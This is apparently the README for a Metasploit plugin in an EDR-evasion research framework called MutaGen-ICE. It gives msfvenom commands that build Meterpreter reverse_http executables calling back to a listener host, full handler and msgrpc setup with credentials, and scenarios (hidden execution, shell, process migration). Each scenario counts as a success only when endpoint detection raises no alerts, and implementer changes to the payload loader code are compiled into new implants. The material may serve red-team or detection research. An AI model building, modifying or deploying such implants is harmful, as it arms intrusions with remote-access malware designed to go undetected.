# metasploit

Metasploit Framework integration plugin for MutaGen-ICE, targeting a
`windows/x64/meterpreter` HTTP payload generated from candidate
`~/repos/metasploit-framework` source.

## Contents

| File | Purpose |
| --- | --- |
| `agent_compile.py` | Regenerates a payload by running the candidate worktree's own `msfvenom` (with that tree's `.ruby-version` Ruby and `BUNDLE_GEMFILE`). |
| `callback.py` | `metasploit` callback plugin: authenticates to the running msfconsole's `msgrpc` plugin over HTTP MessagePack RPC, polls `session.list` for `functionality_check`, and drives Meterpreter commands through `session.meterpreter_run_single` / `session.interactive_read` for `c2_scenarios`. |
| `requirements.txt` | Third-party Python dependency for `callback.py` (`msgpack`). |
| `config.json` | Example MutaGen-ICE project config for `~/repos/metasploit-framework`, `windows/x64/meterpreter_reverse_http` (stageless) on `192.168.88.13:8888`, and `msgrpc` on `127.0.0.1:55552`. |
| `config_staged.json` | Same example using the staged payload `windows/x64/meterpreter/reverse_http` in a separate `.mutagen/metasploit_staged/` work tree. |
| `interfacing.md` | Notes on the `msgrpc` RPC protocol and payload generation. |

## Python dependencies

The callback plugin decodes and encodes `msgrpc` MessagePack RPC bodies with
the `msgpack` library instead of a hand-written codec. Install its requirements
into the repository virtual environment:

```bash
uv pip install --python .venv/bin/python -r plugin/metasploit/requirements.txt
# or: .venv/bin/python -m pip install -r plugin/metasploit/requirements.txt
```

## Build tool

```bash
plugin/metasploit/agent_compile.py \
  --root /home/dobin/repos/metasploit-framework \
  --payload windows/x64/meterpreter_reverse_http \
  --lhost 192.168.88.13 --lport 8888 \
  --format exe --out tmp/msf_http_8888.exe
```

Equivalent manual command:

```bash
cd ~/repos/metasploit-framework
./msfvenom -p windows/x64/meterpreter_reverse_http \
  LHOST=192.168.88.13 LPORT=8888 -f exe -o tmp/msf_http_8888.exe
```

For MutaGen-ICE experiments the build command uses `--root .` from the
candidate worktree. `agent_compile.py` invokes `ruby <worktree>/msfvenom` with
`BUNDLE_GEMFILE=<worktree>/Gemfile`, so changes made by the implementer to the
framework's payload/stager/loader modules (or candidate-local
`data/meterpreter` overrides) are what gets compiled. It resolves Ruby from
`--ruby`, `MSF_RUBY`, the tree's `.ruby-version` via rbenv
(`~/.rbenv/versions/<version>/bin/ruby`), or `PATH`, and prepends that Ruby's
bin directory to `PATH` for the build.

Useful options (see `--help`):

- `--option KEY=VALUE` — repeatable extra msfvenom datastore option.
- `-e/--encoder`, `-i/--iterations`, `-b/--bad-chars`, `-a/--arch`,
  `--platform`, `-s/--space`, `-n/--nops`, `--smallest`, `--template`,
  `-k/--keep`, `--encrypt`, `--encrypt-key`, `--encrypt-iv`, `--timeout`.

Results are emitted to `--out` (relative paths resolve against the current
directory; the config uses `tmp/msf_http_8888.exe`, which is already gitignored
by metasploit-framework). Progress is printed on stderr, the resolved output
path on stdout.

Note: the config uses the stageless payload
`windows/x64/meterpreter_reverse_http` (~276 KB exe), which embeds the
Meterpreter stage, loader, and transport config directly in the generated exe.
metasploit-framework contains the framework and payload/stager generators; the
native Meterpreter agent (`metsrv.dll` and extensions) is shipped by the
`metasploit-payloads` gem. Candidate-built DLLs placed in the worktree's
`data/meterpreter/` override the gem at generation time. With a staged payload
such as `windows/x64/meterpreter/reverse_http`, instead, `msfvenom` emits only
the first-stage stager and the running handler serves the second stage from
its own framework's `metasploit-payloads` binaries.

## Metasploit setup

The handler and the `msgrpc` plugin must run in the same msfconsole process so
`session.list` sees the handler's sessions. Use the handler payload matching the
config you are running.

For `config.json` (stageless):

```text
use exploit/multi/handler
set PAYLOAD windows/x64/meterpreter_reverse_http
set LHOST 0.0.0.0
set LPORT 8888
set ExitOnSession false
run -j
load msgrpc User=msf Pass=mutagen ServerHost=127.0.0.1 ServerPort=55552
```

For `config_staged.json` (staged), set the staged payload name instead:

```text
use exploit/multi/handler
set PAYLOAD windows/x64/meterpreter/reverse_http
set LHOST 0.0.0.0
set LPORT 8888
set ExitOnSession false
run -j
load msgrpc User=msf Pass=mutagen ServerHost=127.0.0.1 ServerPort=55552
```

Both example configs use `192.168.88.13:8888` and `msgrpc` on
`127.0.0.1:55552`, and expect the same `msf`/`mutagen` credentials. Run only one
handler on port 8888 at a time (or use a different `LPORT` for each config).

The config's callback credentials match `load msgrpc User=msf Pass=mutagen ...`.
If a handler is already running, just run the `load msgrpc ...` line in that
same console. Verify callback detection from the repo with:

```bash
python - <<'PY'
from pprint import pprint
from mutagen_ice.callbacks import create_callback
from mutagen_ice.config import CallbackConfig
cb = create_callback(CallbackConfig(type="metasploit", options={
    "host": "127.0.0.1", "port": 55552, "password": "mutagen",
}))
pprint(cb.list_callbacks())
PY
```

## Starting the C2 server

Start `msfconsole` with the matching handler and `msgrpc` in the background:

```bash
.venv/bin/python plugin/metasploit/start_c2.py
# staged config:
.venv/bin/python plugin/metasploit/start_c2.py --config plugin/metasploit/config_staged.json
```

The script reads `--payload`, `--lport` and the callback RPC settings from the
selected config. It starts an `exploit/multi/handler` with the matching staged
or stageless payload (both configs use port 8888, so it stops a previously
managed handler when the payload changes) and loads `msgrpc` with the callback
credentials. Use `--status` / `--stop` to manage it; the log and state are
stored under `~/.cache/mutagen-ice/c2/`.

## Callback plugin

`functionality_check.callback` options:

| Option | Default | Meaning |
| --- | --- | --- |
| `type` | — | `metasploit`. |
| `host` | `127.0.0.1` | RPC host (`MSF_RPC_HOST`). |
| `port` | `55552` | RPC port; `msgrpc` default is 55552, `msfrpcd` default is 55553 (`MSF_RPC_PORT`). |
| `endpoint` | `/api/` | RPC HTTP path; alias `uri` (`MSF_RPC_ENDPOINT`). |
| `username` | `msf` | RPC username; alias `user` (`MSF_RPC_USER`). |
| `password` | unset | RPC password; alias `pass` (`MSF_RPC_PASS`). |
| `token` | unset | Optional pre-existing/permanent auth token (`MSF_RPC_TOKEN`). |
| `ssl` | `false` | Use HTTPS (msgrpc default is plain HTTP) (`MSF_RPC_SSL`). |
| `verify_tls` | `false` | Verify TLS certificates when `ssl` is enabled. |
| `request_timeout_s` | `10` | Per-request HTTP timeout (`MSF_RPC_TIMEOUT_S`). |
| `timeout_s` | `30` | How long to wait for a new session after execution. |
| `poll_interval_s` | `1` | Polling interval. |

`session.list` is keyed by the framework's monotonically allocated session ID
(never reused within a server run). The plugin returns each session with `id`
set to that session ID string, `sid` as an integer, `kind: "session"`, plus the
safe session summary fields (`type`, `tunnel_local`, `tunnel_peer`,
`via_exploit`, `via_payload`, `desc`, `info`, `workspace`, `session_host`,
`session_port`, `target_host`, `username`, `uuid`, `exploit_uuid`, `routes`,
`arch`, `platform`). No credentials/keys are included.

## Scenarios

Configured in `plugin/metasploit/config.json` (and `config_staged.json`) under
`c2_scenarios`. Scenario `commands` use Meterpreter console syntax and are sent
with `session.meterpreter_run_single`; output is collected from
`session.interactive_read` (the session's output buffer). A `shell` command
spawns a Meterpreter shell channel, writes the command plus a unique completion
marker via `session.interactive_write`, and returns the captured stdout.

| Scenario command | Notes |
| --- | --- |
| `execute -f <file> [options]` | Runs Meterpreter's `execute` command (`-f file`, `-a "$args"`, `-H` hidden, `-c` channelized, `-m` execute from memory with `-d <dummy>`). Returns `Process <pid> created.` output. With `-m`, `<file>` is a local file on the Metasploit host which Meterpreter uploads and runs in memory. |
| `shell <command...>` | Opens a Meterpreter `shell` channel and runs `<command>` in it, returning the shell output. |
| `migrate <pid\|process-name> [options]` | Migrates Meterpreter to the target process with `migrate <pid>`. Process names (or `-N <name>`) are resolved through Meterpreter's `ps` command, preferring an x64 process. Supports `-P <pid>`, `-t <seconds>` and Linux-only `-p <dir>`. |

### Local program execution (`local_program_execution`)

1. `execute -f tasklist.exe` — starts `tasklist.exe` directly through
   Meterpreter (`Process <pid> created.`).

Expectation: command output contains `Process` and `created.`, and
DetonatorAgent reports no EDR alerts during the full scenario runtime. Command
success is only a precondition; alerts emitted during or shortly after
execution fail the scenario.

### Shell (`shell`)

1. `shell tasklist.exe` — runs `tasklist.exe` through a Meterpreter shell channel
   and captures its output.

Expectation: command output contains `Image Name` and `tasklist.exe`, and
DetonatorAgent reports no EDR alerts during the full scenario runtime.

### Migrate (`migrate`)

1. `migrate StartMenuExperienceHost.exe` — resolves the PID of
   `StartMenuExperienceHost.exe` through Meterpreter `ps` (preferring the x64
   process) and runs `migrate <pid>`.

Expectation: command output contains `Migration completed successfully`, and
DetonatorAgent reports no EDR alerts during the full scenario runtime. The
Meterpreter session ID continues after migration.

## Example config

`agent_compile.py` requires `--payload` and `--format`; the example configs
supply them explicitly.

`config.json` (stageless) uses:
- source: `/home/dobin/repos/metasploit-framework` (copied to `.mutagen/metasploit/repo`),
- work tree: `.mutagen/metasploit/`,
- build: `plugin/metasploit/agent_compile.py --root .` with
  `windows/x64/meterpreter_reverse_http`, `LHOST=192.168.88.13`, `LPORT=8888`,
  format `exe`,
- output: `tmp/msf_http_8888.exe` (ignored by metasploit-framework's `.gitignore`),
- callback detection: `type: "metasploit"` on `127.0.0.1:55552` (`msgrpc`).

`config_staged.json` uses the staged payload
`windows/x64/meterpreter/reverse_http` and a separate work tree
(`.mutagen/metasploit_staged/`, `project_id: "metasploit_staged"`). The
handler must then use the matching staged payload name; the handler serves the
second-stage Meterpreter DLL from its own framework's `metasploit-payloads`
binaries.

Run with:

```bash
python -m mutagen_ice.cli init plugin/metasploit/config.json
python -m mutagen_ice.cli run plugin/metasploit/config.json

# or the staged variant
python -m mutagen_ice.cli init plugin/metasploit/config_staged.json
python -m mutagen_ice.cli run plugin/metasploit/config_staged.json
```

See `plugin/metasploit/test_metasploit.py` for unit coverage and `interfacing.md` for the
RPC protocol details.
